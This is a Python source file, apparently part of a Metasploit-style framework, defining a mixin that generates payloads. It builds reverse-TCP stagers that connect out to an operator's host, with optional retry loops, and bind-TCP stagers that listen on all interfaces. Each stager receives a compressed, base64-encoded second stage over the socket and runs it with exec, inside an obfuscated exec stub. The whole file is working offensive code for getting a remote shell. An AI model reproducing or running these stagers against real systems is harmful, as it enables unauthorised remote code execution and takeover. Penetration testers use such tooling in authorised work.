import base64
import zlib


class PythonPayload:
    """Mixin that provides Python payload generation helpers as instance methods."""

    #: Zlib compression makes output size non-deterministic.
    FORCE_DYNAMIC_CACHED_SIZE = True

    def create_exec_stub(self, python_code):
        """Encode *python_code* in a zlib + base64 exec stub."""
        compressed = zlib.compress(python_code.encode("utf-8"))
        encoded = base64.b64encode(compressed).decode("ascii")
        return f"exec(__import__('zlib').decompress(__import__('base64').b64decode(__import__('codecs').getencoder('utf-8')('{encoded}')[0])))"

    def py_create_exec_stub(self, python_code: str) -> str:
        """Create a compressed Python execution stub."""
        return self.create_exec_stub(python_code)

    def generate_reverse_tcp(
        self,
        host,
        port,
        retry_count=0,
        retry_wait=0.0,
    ):
        """Generate a Python reverse-TCP stager and wrap it in create_exec_stub."""
        needs_time = retry_wait > 0
        imports = "import socket,zlib,base64,struct" + (",time" if needs_time else "")
        cmd = imports + "\n"
        if retry_wait == 0 and retry_count == 0:
            # No retry - connect once (old-style, matches MSF when retry options absent)
            cmd += "s=socket.socket(2,socket.SOCK_STREAM)\n"
            cmd += f"s.connect(('{host}',{port}))\n"
        else:
            # Retry loop
            if retry_count > 0:
                cmd += f"for x in range({retry_count}):\n"
            else:
                cmd += "while 1:\n"
            cmd += "\ttry:\n"
            cmd += "\t\ts=socket.socket(2,socket.SOCK_STREAM)\n"
            cmd += f"\t\ts.connect(('{host}',{port}))\n"
            cmd += "\t\tbreak\n"
            cmd += "\texcept:\n"
            if retry_wait <= 0:
                cmd += "\t\tpass\n"
            else:
                cmd += f"\t\ttime.sleep({retry_wait})\n"

        # Receive and exec the stage
        cmd += "l=struct.unpack('>I',s.recv(4))[0]\n"
        cmd += "d=s.recv(l)\n"
        cmd += "while len(d)<l:\n"
        cmd += "\td+=s.recv(l-len(d))\n"
        cmd += "exec(zlib.decompress(base64.b64decode(d)),{'s':s})\n"

        return self.create_exec_stub(cmd)

    def generate_bind_tcp(self, port):
        """Generate a Python bind-TCP stager and wrap it in create_exec_stub."""
        cmd = "import zlib,base64,socket,struct\n"
        cmd += "b=socket.socket(2,socket.SOCK_STREAM)\n"
        cmd += f"b.bind(('0.0.0.0',{port}))\n"
        cmd += "b.listen(1)\n"
        cmd += "s,a=b.accept()\n"
        cmd += "l=struct.unpack('>I',s.recv(4))[0]\n"
        cmd += "d=s.recv(l)\n"
        cmd += "while len(d)<l:\n"
        cmd += "\td+=s.recv(l-len(d))\n"
        cmd += "exec(zlib.decompress(base64.b64decode(d)),{'s':s})\n"

        return self.create_exec_stub(cmd)
